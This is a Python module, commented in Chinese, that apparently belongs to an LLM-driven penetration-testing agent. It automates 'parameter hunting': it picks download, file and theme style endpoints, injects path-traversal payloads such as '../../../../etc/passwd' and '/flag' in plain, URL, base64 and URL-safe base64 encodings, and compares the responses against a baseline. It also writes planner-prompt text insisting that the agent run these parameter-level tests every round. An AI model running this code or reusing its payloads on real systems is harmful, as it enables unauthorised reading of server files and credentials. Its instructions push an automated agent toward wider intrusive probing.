"""确定性「参数猎取」：把目标自己暴露的入口变成可验证的参数探针。

动机：拿到后台/会员页面后，LLM 经常把「页面返回 200」当成结论，不会主动去试
「这条入口可能还接受什么参数」（线上实测 5 轮 steer 都没试出来）。这里把
"入口 + 资源参数名 + 编码族 + 穿越 payload" 做成确定性任务，由 executor 在认证态下
前几轮排入，结果与基线比对后由 Reflector 判定。

**不做产品语法识别**（2026-11-29 第三次修正）：
- 早先的实现只认蝉知 ``?m=&f=``；后来改成认一套参数键表（``m/c/f/a/act/op``）
  并给"主题参数先发 safe64"这类产品偏好——两者都是"把某个 CMS 的语法写进
  Python"，换目标就失效或变成噪声，且产品一升级就得改代码。
- 现在只保留两类**与产品无关**的事实：
  1) **资源词根**：``RESOURCE_WORDS``（download/file/theme/template/upload/…）
     ——"取资源类接口"的通用词汇。出现在参数名、参数值或路径末段任一位置，
     该入口即进入参数矩阵；``list``/``index``/``edit`` 这类导航动作不入选。
  2) **资源参数名**：``RESOURCE_PARAMS`` ——只替换/追加这一类参数；动作选择器
     （``m``/``f``/``a``/``id`` 之类）永不被改写，避免把入口本身打坏。
- 产品知识（某 CMS 用 safe64、某参数叫 theme）属于**知识库**
  （``knowledge/reference/known-chains.yaml``），由指纹命中后进提示词让模型
  自己用，不再由本模块按产品名分支。

**预算怎么花（编码先于扩展，2026-11-29 修正）**：4 个 payload × 4 种编码 × N 个入口参数
远超每轮 6 条的预算，穷举会把轮次烧光。顺序按"假设的代价"排：
1) 先给每个入口的**主参数**打一发最便宜的探针（明文 + 首个 payload）——建立基线；
2) 紧接着把**同一个参数的编码族**走完（URL 编码 / base64 / safe64）。理由：
   明文打过去没有任何响应差异，**不能**推出"这个参数被忽略"——很多应用只是
   期望参数换一种表示形态（带前缀编码、只吃 base64 的值）；用"没有差异"当闸门
   去禁掉编码族，会让这类目标永远试不出来。编码族比扩展到下一个参数便宜得多
   （同一个参数的假设空间小），所以先穷尽一个参数的所有表示，再换参数。
3) 只有在"某个参数已被证明会改变响应"（``accepted``）时，才值得为它铺开
   全部 payload（多试几个文件名）；否则每个参数只试最便宜的那几个 payload。
4) 参数之间、入口之间轮转：主参数全部试完才轮到次参数，避免第一个入口的
   三个参数吃满预算。

设计约束：
- 每轮 ≤ ``MAX_PER_ROUND`` 条、全程 ≤ ``MAX_TOTAL`` 条；
- 同一 ``(入口, 参数, 编码, payload)`` 只打一次（``tried`` 集合去重）；
- 不判断"这是漏洞"，只产出事实（状态/长度/内容），判定仍归 LLM 与 Reflector。
"""

from __future__ import annotations

import base64
import re
from typing import Any, Dict, Iterator, List, Optional, Sequence, Set, Tuple
from urllib.parse import parse_qs, quote, urlsplit

MAX_PER_ROUND = 6
# 一次会话内的总预算：6 条/轮 × 4 轮。编码族进了第一轮之后，"每个主参数
# 4 种表示"就要 4 条，18 条只够两个参数，够不到第二个参数层。
MAX_TOTAL = 24

# 「取资源类接口」的通用词根：参数名、参数值、路径末段任一命中即算候选入口。
# 刻意不含 list/index/edit/add/save 这类导航或写操作词——它们不是"取资源"。
RESOURCE_WORDS: Tuple[str, ...] = (
    "download", "readfile", "getfile", "export", "backup", "upload",
    "browse", "theme", "template", "file", "path", "dir", "image",
    "preview", "dump", "read", "view", "src",
)
# 长词在前，"downloadtheme" 先命中 download，再退到 file
_RESOURCE_WORD_RE = re.compile(
    r"(?:" + "|".join(re.escape(w) for w in sorted(RESOURCE_WORDS, key=len, reverse=True)) + r")",
    re.I,
)

# 资源参数名（**只**对这些参数做替换/追加）：动作选择器不在其中，永不被改写。
RESOURCE_PARAMS: Tuple[str, ...] = (
    "file", "path", "theme", "template", "filename", "filepath",
    "name", "src", "url", "dir", "page", "id",
)

# 参数取值里出现这些形状，说明它是"资源引用"而不是选择器（`file=readme.txt`）
PARAM_VALUE_HINT = re.compile(r"\.(?:txt|zip|tar|gz|log|conf|ini|php\d?|jsp|bak)\b|/", re.I)

# 低成本穿越 payload（只含通用文件位置，不含任何具体产品的路径）。
# 顺序 = 假设的代价顺序：越短的路径越可能一次就命中，也越不容易被应用规范化掉。
PAYLOADS: Tuple[str, ...] = (
    "/flag",
    "../../../../flag",
    "/etc/passwd",
    "../../../../etc/passwd",
)


def safe64(value: str) -> str:
    """base64 的 URL 安全变体（+→-、/→_、去 =）；不少 CMS 用它编码参数。"""
    raw = base64.b64encode(str(value).encode("utf-8", "replace")).decode("ascii")
    return raw.replace("+", "-").replace("/", "_").replace("=", "")


def encode_variants(value: str) -> List[Tuple[str, str]]:
    """参数值的编码族（成本顺序）：明文 / URL 编码 / safe64 / base64。

    2026-12-02 实测：`theme` 只吃 **去填充的 URL-safe base64**（`L2ZsYWc`），而标准
    base64（`L2ZsYWc=`）返回兜底页；预算 6 条/轮时，标准 base64 排在 safe64 前面
    会把 safe64 挤出预算，于是"编码族试过、结论是没反应"。两者成本一样，先试
    URL-safe 去填充那种（CMS 传参更常见）。
    """
    return [
        ("plain", str(value)),
        ("urlencode", quote(str(value), safe="")),
        ("safe64", safe64(value)),
        ("base64", base64.b64encode(str(value).encode("utf-8", "replace")).decode("ascii")),
    ]


def ordered_variants(value: str) -> List[Tuple[str, str]]:
    """一条值的编码族（保持成本顺序；产品偏好交知识库，不在这里分支）。"""
    return encode_variants(value)


# ── 入口判定（与产品无关）────────────────────────────────────────────────

def looks_like_action(query: str, path: str = "") -> bool:
    """入口是否像"取资源/取文件"的动作：query 或路径末段命中资源词根。"""
    segs = [s for s in str(path or "").split("/") if s]
    last = re.sub(r"\.[A-Za-z0-9]{1,5}$", "", segs[-1]) if segs else ""
    return bool(_RESOURCE_WORD_RE.search(" ".join([str(query or ""), last])))


def _norm(url: str) -> str:
    u = str(url or "").strip()
    if u.startswith(("http://", "https://")):
        sp = urlsplit(u)
        u = sp.path + (("?" + sp.query) if sp.query else "")
    return u


def _label(query: str) -> str:
    """入口标签：就是它的 query（``m=ui&f=downloadtheme``），不做语法归一。"""
    return str(query or "")[:80]


def _action_text(route: Dict[str, str]) -> str:
    """路由的"动作文本"：query 里的取值 + 路径末段，用于推导资源参数。"""
    parts: List[str] = []
    for val in parse_qs(str(route.get("query") or ""), keep_blank_values=True).values():
        parts.extend(str(x) for x in val if x)
    segs = [s for s in str(route.get("path") or "").split("/") if s]
    if segs:
        parts.append(re.sub(r"\.[A-Za-z0-9]{1,5}$", "", segs[-1]))
    return " ".join(parts).lower()


def derived_params(route: Dict[str, str]) -> List[str]:
    """由动作文本**按词根匹配**推导资源参数（downloadtheme → theme）。"""
    low = _action_text(route)
    return [p for p in RESOURCE_PARAMS if p.lower() in low]


def action_routes(surface: Dict[str, Any], limit: int = 24) -> List[Dict[str, str]]:
    """从 surface 里挑出「取资源类入口」，按证据强弱排序。"""
    scored: List[Tuple[int, Dict[str, str]]] = []
    seen: Set[str] = set()
    forms = [str(f.get("action") or "") for f in (surface or {}).get("forms") or []
             if isinstance(f, dict)]
    for route in (surface or {}).get("routes") or []:
        if not isinstance(route, dict):
            continue
        url = _norm(route.get("url") or "")
        if not url or url.startswith(("/robots.txt", "/sitemap")):
            continue
        if str(route.get("existence") or "") not in ("real", "unknown"):
            continue
        parts = urlsplit(url)
        key = parts.path + (("?" + parts.query) if parts.query else "")
        if key in seen or not looks_like_action(parts.query, parts.path):
            continue
        seen.add(key)
        qs = parse_qs(parts.query, keep_blank_values=True)
        score = 3 if any(p.lower() in RESOURCE_PARAMS for p in qs) else 0
        score += 2 if any(PARAM_VALUE_HINT.search(str(v[0])) for v in qs.values() if v) else 0
        score += 2 if any(f.split("?")[0].endswith(parts.path) and "?" in f for f in forms) else 0
        score += 1 if qs else 0
        # 2026-12-02 实测：`m=ui&f=downloadtheme` 自身不带 theme 参数，旧打分把它排到
        # 十几名开外，24 条预算全花在别的入口上，编码族（safe64）一次都没轮到。
        # 能从动作文本推出资源参数的入口，才是"参数矩阵"最该打的那类。
        _route = {"url": key, "path": parts.path, "query": parts.query}
        score += 4 if derived_params(_route) else 0
        if re.search(r"(download|read|get|load|export|template|file|theme|attach)", key, re.I):
            score += 2
        scored.append((score, {"url": key, "path": parts.path, "query": parts.query,
                               "label": _label(parts.query) or parts.path}))
    scored.sort(key=lambda x: -x[0])
    return [r for _, r in scored[:limit]]


def _existing_params(surface: Dict[str, Any], route: Dict[str, str]) -> List[str]:
    """**同路径**表单里的资源参数（登录表单的 account/password 不能算进来）。"""
    path = str(route.get("path") or "")
    out: List[str] = []
    for form in (surface or {}).get("forms") or []:
        if not isinstance(form, dict):
            continue
        action = _norm(form.get("action") or "")
        if not action.startswith(path):
            continue
        for p in form.get("params") or []:
            p = str(p)
            if p and p not in out and p.lower() in RESOURCE_PARAMS:
                out.append(p)
    return out[:6]


def _route_params(route: Dict[str, str], surface: Dict[str, Any]) -> List[str]:
    """一条入口该试哪些参数，按"证据强弱"排序：

    1) 入口自带、且值看起来就是文件引用（``file=readme.txt``）——已经证明这里放
       的就是资源位置；
    2) 动作文本里出现资源词根推导出来的参数（``downloadtheme`` → ``theme``）；
    3) 其它入口自带资源参数（``id=7``）；
    4) 同路径表单里的资源参数；5) 通用资源参数表。
    """
    out: List[str] = []
    qs = parse_qs(str(route.get("query") or ""), keep_blank_values=True)
    own = [p for p in qs if p.lower() in RESOURCE_PARAMS]
    for p in own:
        vals = [str(v) for v in qs.get(p) or [] if str(v)]
        if any(PARAM_VALUE_HINT.search(v) for v in vals) and p not in out:
            out.append(p)
    for p in derived_params(route):
        if p not in out:
            out.append(p)
    for p in own:
        if p not in out:
            out.append(p)
    for p in _existing_params(surface, route):
        if p not in out:
            out.append(p)
    for p in RESOURCE_PARAMS:
        if p not in out:
            out.append(p)
        if len(out) >= 6:
            break
    return out[:3]


def _set_param(query: str, param: str, value: str) -> str:
    """把 query 里的 param 换成 value；没有就追加（不产生重复键）。"""
    parts: List[str] = []
    replaced = False
    for seg in str(query or "").split("&"):
        if not seg:
            continue
        if seg.split("=", 1)[0] == param:
            parts.append(f"{param}={value}")
            replaced = True
        else:
            parts.append(seg)
    if not replaced:
        parts.append(f"{param}={value}")
    return "&".join(parts)


def _pairs(routes: Sequence[Dict[str, str]], surface: Dict[str, Any]
           ) -> List[Tuple[int, Dict[str, str], str]]:
    """(层号, 入口, 参数)：层 0 是各入口的主参数，层 1/2 是次参数。

    按入口分组会让第一条入口的三个参数吃满首轮预算，后面入口一次都轮不到；
    分层能让"每条入口的主参数"先被摸到，再逐层扩展。
    """
    per_route = [(route, _route_params(route, surface)) for route in routes]
    out: List[Tuple[int, Dict[str, str], str]] = []
    for i in range(3):
        for route, params in per_route:
            if i < len(params):
                out.append((i, route, params[i]))
    return out


def pair_key(route: Dict[str, str], param: str) -> str:
    """(入口, 参数) 的稳定键——executor 用它与响应差分结果对齐。"""
    return f"{route.get('path') or ''}?{param}"


def _candidates(pairs: Sequence[Tuple[int, Dict[str, str], str]],
                accepted: Set[str]) -> Iterator[Tuple[Dict[str, str], str, str, str, str]]:
    """候选流：同一参数的"表示形态"先穷尽，再扩展到下一个参数。

    顺序依据是**假设的代价**：换编码（同一个参数，另一种表示）比换参数或换
    payload（另一个假设）更便宜；而"明文没有响应差异"并不能证明参数被忽略——
    应用可能只是期望另一种编码形态。所以编码族不能以"已观察到差异"为闸门。
    """
    first = PAYLOADS[0]
    layers = sorted({layer for layer, _, _ in pairs})
    for layer in layers:
        group = [(route, param) for lay, route, param in pairs if lay == layer]
        # 1) 每个参数一发最便宜的明文探针（建立"这个参数有没有反应"的基线）
        for route, param in group:
            yield route, param, first, "plain", first
        # 2) 同一个参数换编码族：明文无差异也可能是期望别的表示形态
        for route, param in group:
            for enc, val in encode_variants(first)[1:]:
                yield route, param, first, enc, val
        # 3) 已观察到"这个参数会改变响应"时，才为它铺开全部 payload × 编码
        for route, param in group:
            if pair_key(route, param) not in accepted:
                continue
            for payload in PAYLOADS[1:]:
                for enc, val in encode_variants(payload):
                    yield route, param, payload, enc, val
        # 4) 其余 payload 的明文：便宜，且能排除"只是这个文件名不对"
        for route, param in group:
            if pair_key(route, param) in accepted:
                continue
            for payload in PAYLOADS[1:]:
                yield route, param, payload, "plain", payload


def plan_tasks(surface: Dict[str, Any], target: str = "",
               session: str = "", tried: Optional[Set[str]] = None,
               max_tasks: int = MAX_PER_ROUND, max_total: int = MAX_TOTAL,
               accepted: Optional[Set[str]] = None) -> List[Dict[str, Any]]:
    """生成参数矩阵任务（http_request GET）。

    ``tried`` 会被原地更新（调用方持有同一个集合即可跨轮去重）；
    ``accepted`` 是「响应与基线不同」的 ``pair_key`` 集合，决定是否加码编码族。
    """
    tried = tried if tried is not None else set()
    if len(tried) >= max_total:
        return []
    base = str(surface.get("target") or target or "").rstrip("/")
    origin = ""
    if base.startswith(("http://", "https://")):
        sp = urlsplit(base)
        origin = f"{sp.scheme}://{sp.netloc}"
    pairs = _pairs(action_routes(surface), surface)
    if not pairs:
        return []
    tasks: List[Dict[str, Any]] = []
    for route, param, payload, enc, val in _candidates(pairs, accepted or set()):
        key = f"{route['url']}|{param}|{enc}|{payload}"
        if key in tried:
            continue
        tried.add(key)
        url = (origin + route["path"]) if origin else route["path"]
        query = _set_param(route.get("query") or "", param, val)
        tasks.append({
            "tool": "http_request",
            "arguments": {
                "method": "GET", "url": f"{url}?{query}" if query else url,
                **({"session": session} if session else {}),
                "label": "param_hunt",
            },
            "description": (
                f"参数猎取：{route.get('label') or route['url']} 的 {param}=<{enc}>{payload}"
                " —— 与软404基线比对长度/标题/内容，出现文件内容或长度差异即命中"
            ),
        })
        if len(tasks) >= max_tasks or len(tried) >= max_total:
            break
    return tasks


def candidates_hint(surface: Dict[str, Any], max_chars: int = 900) -> str:
    """给 Planner 的参数矩阵提示（与 executor 注入同一批候选）。"""
    routes = action_routes(surface)
    if not routes:
        return ""
    lines = ["", "━━━ 参数矩阵候选（服务端生成；这些入口没有已知参数，"
                 "必须在本轮或下一轮做参数级测试，不能只记录「页面可访问」）━━━"]
    used = sum(len(x) + 1 for x in lines)
    for r in routes:
        params = _route_params(r, surface)
        line = (f"  · {r.get('label') or r['url']} → GET {r['url']}  建议参数: "
                + ", ".join(params) + "（先明文试一发，响应有差异再加码编码族）")
        if used + len(line) + 1 > max_chars:
            break
        lines.append(line)
        used += len(line) + 1
    return "\n".join(lines)
